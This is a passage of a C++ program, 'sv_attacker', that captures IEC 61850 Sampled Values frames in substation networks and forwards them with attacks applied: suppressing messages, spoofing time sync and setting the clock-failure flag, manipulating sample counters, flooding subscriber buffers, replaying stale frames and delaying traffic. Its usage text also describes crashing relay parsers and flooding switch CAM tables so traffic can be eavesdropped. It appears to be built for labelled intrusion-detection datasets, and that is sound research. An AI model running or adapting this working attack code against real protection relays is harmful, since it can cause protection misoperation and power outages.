                out_frames.push_back(build_l2_frame_from_fields(fields, samples, fields.apdu.smpCnt, spoof_mac));
            }
        } else if (cfg.scenario == Scenario::MSG_SUPPRESSION) {
            // State machine: drop 5-10 pkts → forward 1 pkt (marked msg_suppression) → forward 3-8 pkts (normal) → repeat
            if (msg_suppress_drop_remaining > 0) {
                drop_original = true;
                --msg_suppress_drop_remaining;
                if (msg_suppress_drop_remaining == 0) {
                    msg_suppress_mark_next = true;
                    msg_suppress_forward_remaining = rand_int(3, 8);
                }
            } else if (msg_suppress_mark_next) {
                attack = "msg_suppression";
                out_frames.push_back(fields.frame);
                msg_suppress_mark_next = false;
            } else if (msg_suppress_forward_remaining > 0) {
                attack = "normal";
                out_frames.push_back(fields.frame);
                --msg_suppress_forward_remaining;
                if (msg_suppress_forward_remaining == 0) {
                    msg_suppress_drop_remaining = rand_int(5, 10);
                }
            }
        } else if (cfg.scenario == Scenario::TIME_SYNC_ATTACK) {
            // Full time-sync attack per documentation:
            //   1. Set smpSynch = 0 (local clock, not locked to grandmaster)
            //   2. Skew the refrTm timestamp by 1–2 ms  → 18–36° phase error at 50 Hz
            //   3. Set Clock Failure bit (0x80) + Leap-Second-Known (0x40) in time quality
            //      → relay sees "clock unreliable", disables synchronisation checks
            auto samples = samples_from_fields(fields);
            auto frame = fields.frame;
            int synch = 0;  // smpSynch = 0: not locked
            if (!patch_smp_synch(frame, fields, synch))
                frame = build_l2_frame_from_fields(fields, samples, fields.apdu.smpCnt, std::nullopt, synch);
            // Apply timestamp skew: +1 to +2 ms to simulate grandmaster clock spoofing
            int skew_ms = rand_int(1, 2);
            patch_refr_tm(frame, fields, skew_ms, /*corrupt_tq=*/true);
            // frame.refrTmQuality = 0xC0;
            out_frames.push_back(std::move(frame));
        } else if (cfg.scenario == Scenario::SEQUENCE_MANIPULATION) {
            int cur = (std::max)(0, fields.apdu.smpCnt);
            int next = cur;
            if (sequence_mode == "rollback") next = (cur - rollback_offset + SV_WRAP_DEFAULT)% SV_WRAP_DEFAULT;
            else if (sequence_mode == "jump") next = (cur + rand_int(50, 500)) % SV_WRAP_DEFAULT;
            else if (sequence_mode == "zero") next = 0;
            else if (sequence_mode == "random") next = rand_int(0, SV_WRAP_DEFAULT - 1);
            // else if (sequence_mode == "freeze") next = cur;  // repeat same smpCnt — DSP loses equidistant sampling
            // For freeze mode we must NOT patch (value unchanged) but still forward to exercise the path
            auto frame = fields.frame;
            if (sequence_mode != "freeze") {
                if (!patch_smp_cnt(frame, fields, next)) {
                    frame = build_l2_frame_from_fields(fields, samples_from_fields(fields), next);
                }
            }
            out_frames.push_back(std::move(frame));
        } else if (cfg.scenario == Scenario::PACKET_FLOODING) {
            // SV stream rate amplification: for every one legitimate SV frame received,
            // inject N-1 additional copies at incrementing smpCnt values.
            // Target: push the IED subscriber from 4000 pps → 8000-40000+ pps, overflowing
            // its fixed-size hardware SV input buffer.
            //
            // Key difference from DoS and MAC flooding:
            //   - DoS          → exhausts IED application (malformed/extreme-value frames)
            //   - mac_arp      → exhausts switch CAM table (random src MACs, no SV content)
            //   - pkt_flooding → exhausts IED SV buffer by amplifying a VALID stream
            //
            // The src MAC is NOT randomised here — these frames must look like legitimate
            // traffic from the real Merging Unit to be processed by the SV subscriber.
            // Only smpCnt is varied so the IED cannot trivially detect duplicates by value.

            // Forward the original frame first (unmodified).
            out_frames.push_back(fields.frame);

            int burst = rand_int(4, 12);
            for (int i = 1; i <= burst; ++i) {
                int cnt = (fields.apdu.smpCnt + i) % SV_WRAP_DEFAULT;

                // Fast path: patch smpCnt in-place on a copy of the captured frame.
                // This preserves every other header field (src/dst MAC, VLAN, APPID,
                // seqData) so the frame is indistinguishable from a legitimate burst.
                auto dup = fields.frame;
                if (!patch_smp_cnt(dup, fields, cnt)) {
                    // Fallback: full rebuild only if the parser did not record smpCnt_offset
                    // (shouldn't happen for well-formed frames, but safe to handle).
                    dup = build_l2_frame_from_fields(fields, samples_from_fields(fields), cnt);
                }
                out_frames.push_back(std::move(dup));
            }
        } else if (cfg.scenario == Scenario::REPLAY) {

            // ── Wall-clock phase decision ─────────────────────────────────────────────
            // Uses attack_start_sec / attack_duration_sec / normal_gap_sec from Config.
            // Defaults: start=5s, duration=10s, gap=5s.
            if (false) {
                // ── NORMAL PHASE: buffer live frames, forward them unchanged ─────────
                // Only buffer healthy (non-attack) frames for the replay snapshot.
                // Limit buffer depth to replay_depth so the snapshot captures a short
                // window of recent steady-state, not the entire session history.
                replay_buffer.push_back(fields.frame);
                if (replay_buffer.size() > static_cast<size_t>(replay_depth))
                    replay_buffer.pop_front();
                attack = "normal";
                out_frames.push_back(fields.frame);

            } else {
                // ── ATTACK PHASE ─────────────────────────────────────────────────────
                // Step 1: freeze the packets captured during the previous normal window.
                if (!replay_snapshot_taken) {
                    if (!replay_buffer.empty()) {
                        replay_snapshot.assign(replay_buffer.begin(), replay_buffer.end());
                        replay_cursor = 0;
                        replay_snapshot_taken = true;
                        std::cout << "[replay] snapshot frozen: "
                                  << replay_snapshot.size() << " stored frames\n";
                    } else {
                        std::cout << "[replay] attack active but no stored frames are available; dropping live packet\n";
                    }
                }

                if (replay_snapshot_taken) {
                    // Step 2: drop the live packet, inject a stored historical frame
                    drop_original = true;

                    std::vector<uint8_t> replay_frame;
                    if (replay_mode == "random") {
                        replay_frame = replay_snapshot[
                            static_cast<size_t>(rand_int(0, static_cast<int>(replay_snapshot.size()) - 1))];
                    } else {
                        // "cycle", "newest", and "oldest" cycle through the stored sequence.
                        // The receiver sees the exact same waveform loop — smpCnt resets
                        // to the snapshot's starting value and repeats, making the stale
                        // data clearly detectable while still looking like valid SV frames.
                        replay_frame = replay_snapshot[replay_cursor];
                        replay_cursor = (replay_cursor + 1) % replay_snapshot.size();
                    }

                    out_frames.push_back(replay_frame);

                    // Step 3: log the REPLAYED frame's actual smpCnt/samples into CSV
                    // so the dataset shows the historical (stale) values, not the current
                    // live ones.  Always set csv_row_samples here so the fallback path
                    // (which points at the live frame's samples) is never used for replay rows.
                    L2Fields rf;
                    if (parse_l2_fields(replay_frame.data(), replay_frame.size(), rf, true)
                            && !rf.apdu.samples.empty()) {
                        mutated_samples_for_csv = rf.apdu.samples;
                    } else {
                        // Parse failed or no samples decoded — emit zeros rather than
                        // silently logging the live frame's values as if they were replayed.
                        mutated_samples_for_csv.assign(8, 0.0f);
                    }
                    replay_csv_fields = rf;
                    replay_csv_valid = true;
                    csv_row_samples = &mutated_samples_for_csv;
                } else {
                    drop_original = true;
                }
            }
        } else if (cfg.scenario == Scenario::DELAY) {

            int actual_delay_us;
            // if (delay_mode == "random") {
            //     actual_delay_us = delay_ms * 1000 + rand_int(50, 500);
            // } else {
            //     actual_delay_us = delay_ms * 1000;
            // }
            actual_delay_us = delay_ms * 1000;
            // std::cout << "[DELAY] Queuing smpCnt="<< fields.apdu.smpCnt<< std::endl;
            delay_queue.emplace_back(
                std::chrono::high_resolution_clock::now() +
                    std::chrono::microseconds(actual_delay_us),
                fields.frame);

            drop_original = true;

            auto now = std::chrono::high_resolution_clock::now();

            // Release packets whose delay has expired
            while (!delay_queue.empty() &&
                delay_queue.front().first <= now) {
                out_frames.push_back(delay_queue.front().second);
                delay_queue.pop_front();
                // std::cout << "[DELAY] Releasing smpCnt="<< fields.apdu.smpCnt<< std::endl;
            }

            // If attack duration has expired, discard any remaining delayed packets
            if (std::chrono::duration_cast<std::chrono::seconds>(
                    now - start).count() >= cfg.duration) {

                delay_queue.clear();
            }
        }
        if (drop_original && out_frames.empty()) ++dropped;
        // Build the CSV row once here using the already-parsed fields and the correct sample values.
        // For normal-phase packets: csv_row_samples → original captured values, label = "normal".
        // For attack-phase packets: csv_row_samples → mutated values, label = "data_manipulation".
        // For all other scenarios: csv_row_samples → original values, label = scenario name.
        // This completely avoids re-parsing the wire bytes and works for both patched and rebuilt frames.
        // CsvRow csv_row;

        // For MAC_ARP_FLOODING the out_frames contain non-SV Ethernet frames (EtherType 0x0800).
        // make_csv_row_from_packet cannot parse them as SV, so we build per-frame rows inline
        // from the actual frame bytes and skip the SV-parse fallback.
        if (cfg.scenario == Scenario::MAC_ARP_FLOODING) {
            for (const auto& frame : out_frames) {
                CsvRow cam_row;
                cam_row.source      = (frame.size() >= 12) ? mac_to_string(frame.data() + 6) : "N/A";
                cam_row.destination = (frame.size() >= 6)  ? mac_to_string(frame.data())      : "N/A";
                cam_row.type        = "0x0800";
                cam_row.appId = "N/A"; cam_row.length = std::to_string(frame.size());
                cam_row.svID = "N/A"; cam_row.datSet = "N/A";
                cam_row.smpCnt = "N/A"; cam_row.confRev = "N/A";
                cam_row.refrTm = timestamp_to_string(current_timestamp_float());
                cam_row.smpSynch = "N/A"; cam_row.smpRate = "N/A";
                for (auto& ch : cam_row.channels) ch = "0.000";
                cam_row.attack = attack;
                if (send_frame(forward_handle, frame, logger.get(), cam_row)) {
                    ++forwarded;
                } else {
                    ++dropped;
                }
            }
        } else {
            for (const auto& frame : out_frames) {
                CsvRow csv_row;
                if (!make_csv_row_from_packet(frame.data(), frame.size(), attack, csv_row)) {
                    csv_row = make_csv_row(fields, attack, *csv_row_samples);
                }

                if (send_frame(forward_handle, frame, logger.get(), csv_row)) {
                    ++forwarded;
                } else {
                    ++dropped;
                }
            }
        }

        auto now = std::chrono::high_resolution_clock::now();
        if (now - last_status >= std::chrono::seconds(2)) {
            std::cout << scenario_name(cfg.scenario) << " status: sv=" << captured
                      << " forwarded=" << forwarded << " dropped=" << dropped
                      << " parse_errors=" << parse_errors << std::endl;
            last_status = now;
        }
    }

    pcap_close(capture_handle);
    pcap_close(forward_handle);
    std::cout << scenario_name(cfg.scenario) << " complete: sv=" << captured
              << " forwarded=" << forwarded << " dropped=" << dropped
              << " parse_errors=" << parse_errors << std::endl;
    if (logger) {
        logger->stop();
        std::cout << "[csv] queued=" << logger->get_queued_count()
                  << " logged=" << logger->get_logged_count()
                  << " csv_dropped=" << logger->get_dropped_count()
                  << " file=" << cfg.csv_path << std::endl;
    }
}

void print_usage() {
    std::cout << "Usage: sv_attacker [options]\n"
              << "  --scenario <name>          Attack scenario\n"
              << "                               Scenario differentiation:\n"
              << "                               dos           : Application DoS — blasts malformed/extreme-value\n"
              << "                                               SV frames to crash IED parser or relay logic.\n"
              << "                                               Generator mode (not throttled by capture rate).\n"
              << "                               packet_flooding: SV rate amplification — forwards each captured\n"
              << "                                               frame then injects N-1 copies at incremented\n"
              << "                                               smpCnt to overflow the IED SV subscriber buffer.\n"
              << "                                               Same src MAC as real MU (looks legitimate).\n"
              << "                               mac_arp_flooding: CAM table exhaustion — floods the switch\n"
              << "                                               with minimal Ethernet frames (no SV payload)\n"
              << "                                               from thousands of random source MACs, forcing\n"
              << "                                               fail-open (hub) mode for passive eavesdropping.\n"
              << "  --random-attack            Select one of the 13 scenarios at random\n"
              << "  --iface <device>           Capture interface\n"
              << "  --forward-iface <device>   Forward/transmit interface\n"
              << "  --duration <seconds>       Duration (default: 10)\n"
              << "  --app-id <id>              Must be 0x4001; other SV APPIDs are dropped\n"
              << "  --packet-csv <path>        CSV output path\n"
              << "  --csv-queue-size <n>       Max queued CSV packets; 0 means unlimited\n"
              << "  --csv / --no-csv           Enable or disable CSV logging\n"
              << "  --mutation-mode <mode>     DATA_MANIPULATION sub-mode:\n"
              << "                               scale|offset|zero|negate|noise|force_max\n"
              << "                               fault_simulation|phase_inversion|step|ramp\n"
              << "                               fake_sine|phase_shift|harmonic_injection\n"
              << "                               phase_swap_ab|phase_swap_ac\n"
              << "  --replay-mode <mode>       REPLAY sub-mode: cycle|newest|oldest|random\n"
              << "  --delay-mode <mode>        DELAY sub-mode: fixed|random\n"
              << "  --freq-hz <hz>             Grid frequency for sine synthesis (default: 50)\n"
              << "  --phase-shift-deg <deg>    Phase shift angle for phase_shift mode (default: 30)\n"
              << "  --harmonic-frac <frac>     Harmonic amplitude fraction for harmonic_injection (default: 0.3)\n"
              << "  --dm-attack-sec <sec>      Fixed DATA_MANIPULATION attack window duration\n"
              << "  --dm-attack-min-sec <sec>  Random DATA_MANIPULATION attack window minimum (default: 0.25)\n"
              << "  --dm-attack-max-sec <sec>  Random DATA_MANIPULATION attack window maximum (default: 5.0)\n"
              << "  --attack-start-sec <sec>   Warmup before first attack window (default: 5)\n"
              << "  --attack-duration-sec <s>  Each attack window length in seconds (default: 10)\n"
              << "  --normal-gap-sec <sec>     Normal gap between attack windows (default: 5)\n"
              << "  --svid-spoof <id>          Replace svID in DATA_MANIPULATION frames\n"
              << "  --mode-cycle               Cycle through ALL sub-modes sequentially on a flat\n"
              << "                             timeline (no outer attack/normal window cycling).\n"
              << "                             Timeline: [attack-start-sec NORMAL] then:\n"
              << "                               [gap NORMAL] [mode-window-sec MODE[0]]\n"
              << "                               [gap NORMAL] [mode-window-sec MODE[1]] ...\n"
              << "                               [gap NORMAL] [mode-window-sec MODE[N-1]] [gap]\n"
              << "                             attack-duration-sec and normal-gap-sec are IGNORED.\n"
              << "                             Scenarios with sub-modes: data_manipulation (15),\n"
              << "                             man_in_the_middle (15), denial_of_service (4),\n"
              << "                             replay (4), sequence_manipulation (5), delay (2).\n"
              << "                             Others: runs as single continuous attack block.\n"
              << "  --mode-window-sec <s>      Seconds per sub-mode window in cycle mode (default: 1.0)\n"
              << "  --mode-gap-sec <s>         Normal gap between sub-modes in cycle mode (default: 0.5)\n"
              << "  --list-attacks             Print supported attack names\n"
              << "  --list-interfaces          Print Npcap interfaces\n";
}

int main(int argc, char* argv[]) {
    Config cfg;
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--iface" && i + 1 < argc) cfg.capture_iface = argv[++i];
        else if (arg == "--forward-iface" && i + 1 < argc) cfg.forward_iface = argv[++i];
        else if (arg == "--duration" && i + 1 < argc) cfg.duration = std::stoi(argv[++i]);
        else if (arg == "--scenario" && i + 1 < argc) {
            auto parsed = parse_scenario(argv[++i]);
            if (!parsed) {
                std::cerr << "[error] unknown scenario\n";
                return 1;
            }
            cfg.scenario = *parsed;
        } else if (arg == "--random-attack") {
            cfg.scenario = random_attack();
        } else if (arg == "--csv") cfg.enable_csv = true;
        else if (arg == "--no-csv") cfg.enable_csv = false;
        else if (arg == "--packet-csv" && i + 1 < argc) cfg.csv_path = argv[++i];
        else if (arg == "--csv-queue-size" && i + 1 < argc) cfg.csv_queue_size = static_cast<size_t>(std::stoull(argv[++i]));
        else if (arg == "--src-mac" && i + 1 < argc) cfg.src_mac = argv[++i];
        else if (arg == "--dst-mac" && i + 1 < argc) cfg.dst_mac = argv[++i];
        else if (arg == "--app-id" && i + 1 < argc) cfg.app_id = static_cast<uint16_t>(std::stoul(argv[++i], nullptr, 0));
        else if (arg == "--sv-id" && i + 1 < argc) cfg.sv_id = argv[++i];
        else if (arg == "--dat-set" && i + 1 < argc) cfg.dat_set = argv[++i];
        else if (arg == "--smp-rate" && i + 1 < argc) cfg.smp_rate = std::stoi(argv[++i]);
        else if (arg == "--delay-ms" && i + 1 < argc) cfg.delay_ms = std::stoi(argv[++i]);
        else if (arg == "--mutation-mode" && i + 1 < argc) cfg.mutation_mode = argv[++i];
        else if (arg == "--replay-mode" && i + 1 < argc) cfg.replay_mode = argv[++i];
        else if (arg == "--delay-mode" && i + 1 < argc) cfg.delay_mode = argv[++i];
        else if (arg == "--freq-hz" && i + 1 < argc) cfg.freq_hz = std::stod(argv[++i]);
        else if (arg == "--phase-shift-deg" && i + 1 < argc) cfg.phase_shift_deg = std::stod(argv[++i]);
        else if (arg == "--harmonic-frac" && i + 1 < argc) cfg.harmonic_frac = std::stod(argv[++i]);
        else if (arg == "--dm-attack-sec" && i + 1 < argc) cfg.dm_attack_sec = std::stod(argv[++i]);
        else if (arg == "--dm-attack-min-sec" && i + 1 < argc) cfg.dm_attack_min_sec = std::stod(argv[++i]);
        else if (arg == "--dm-attack-max-sec" && i + 1 < argc) cfg.dm_attack_max_sec = std::stod(argv[++i]);
        else if (arg == "--attack-start-sec" && i + 1 < argc) cfg.attack_start_sec = std::stod(argv[++i]);
        else if (arg == "--attack-duration-sec" && i + 1 < argc) cfg.attack_duration_sec = std::stod(argv[++i]);
        else if (arg == "--normal-gap-sec" && i + 1 < argc) cfg.normal_gap_sec = std::stod(argv[++i]);
        else if (arg == "--svid-spoof" && i + 1 < argc) cfg.svid_spoof = argv[++i];
        else if (arg == "--mode-cycle")                  cfg.mode_cycle = true;
        else if (arg == "--mode-window-sec" && i + 1 < argc) cfg.mode_window_sec = std::stod(argv[++i]);
        else if (arg == "--mode-gap-sec"    && i + 1 < argc) cfg.mode_gap_sec    = std::stod(argv[++i]);
        else if (arg == "--list-attacks") {
            for (Scenario scenario : {
                     Scenario::NONE, Scenario::EAVESDROPPING, Scenario::DATA_MANIPULATION,
                     Scenario::DENIAL_OF_SERVICE, Scenario::FALSE_INJECTION, Scenario::REPLAY,
                     Scenario::MAN_IN_THE_MIDDLE, Scenario::PACKET_FLOODING, Scenario::MSG_SUPPRESSION,
                     Scenario::TIME_SYNC_ATTACK, Scenario::SEQUENCE_MANIPULATION,
                     Scenario::MAC_ARP_FLOODING, Scenario::DELAY}) {
                std::cout << "  " << scenario_name(scenario) << "\n";
            }
            return 0;
        } else if (arg == "--list-interfaces") {
            pcap_if_t* alldevs = nullptr;
            char errbuf[PCAP_ERRBUF_SIZE];
            if (pcap_findalldevs(&alldevs, errbuf) == -1) {
                std::cerr << "Error finding devices: " << errbuf << std::endl;
                return 1;
            }
            int idx = 1;
            std::cout << "Npcap interfaces:" << std::endl;
            for (pcap_if_t* d = alldevs; d; d = d->next) {
                std::cout << "  " << idx++ << ". " << (d->name ? d->name : "N/A") << std::endl;
                if (d->description) std::cout << "     " << d->description << std::endl;
            }
            pcap_freealldevs(alldevs);
            return 0;
        } else if (arg == "--help" || arg == "-h") {
            print_usage();
            return 0;
        }
    }

    if (cfg.app_id != TARGET_SV_APP_ID) {
        std::cerr << "[error] this build only operates on APPID 0x4001; other SV streams are dropped\n";
        return 1;
    }
    if (cfg.dm_attack_sec < 0.0 || cfg.dm_attack_min_sec <= 0.0 ||
        cfg.dm_attack_max_sec < cfg.dm_attack_min_sec) {
        std::cerr << "[error] invalid DATA_MANIPULATION attack duration settings\n";
        return 1;
    }

    std::cout << "Starting SV attack forwarding (C++ version)" << std::endl;
    std::cout << "Scenario: " << scenario_name(cfg.scenario) << std::endl;
    std::cout << "Target APPID: 0x4001" << std::endl;
    std::cout << "Capture interface: " << cfg.capture_iface << std::endl;
    std::cout << "Forward interface: " << cfg.forward_iface << std::endl;
    std::cout << "Duration: " << cfg.duration << " seconds" << std::endl;
    if (!cfg.mutation_mode.empty()) std::cout << "Mutation mode: " << cfg.mutation_mode << std::endl;
    if (cfg.scenario == Scenario::DATA_MANIPULATION) {
        if (cfg.dm_attack_sec > 0.0) {
            std::cout << "DM attack window: fixed " << cfg.dm_attack_sec << " seconds" << std::endl;
        } else {
            std::cout << "DM attack window: random " << cfg.dm_attack_min_sec
                      << "-" << cfg.dm_attack_max_sec << " seconds" << std::endl;
        }
    }
    if (!cfg.replay_mode.empty())   std::cout << "Replay mode:   " << cfg.replay_mode   << std::endl;
    if (!cfg.delay_mode.empty())    std::cout << "Delay mode:    " << cfg.delay_mode     << std::endl;
    if (!cfg.svid_spoof.empty())    std::cout << "svID spoof:    " << cfg.svid_spoof     << std::endl;
    std::cout << "Grid freq: " << cfg.freq_hz << " Hz" << std::endl;
    if (cfg.mode_cycle) {
        std::cout << "Mode cycling:  ENABLED  (window=" << cfg.mode_window_sec
                  << "s  gap=" << cfg.mode_gap_sec << "s)" << std::endl;
    }
    if (cfg.enable_csv) std::cout << "CSV logging: " << cfg.csv_path << std::endl;

    forward_packets(cfg);
    return 0;
}
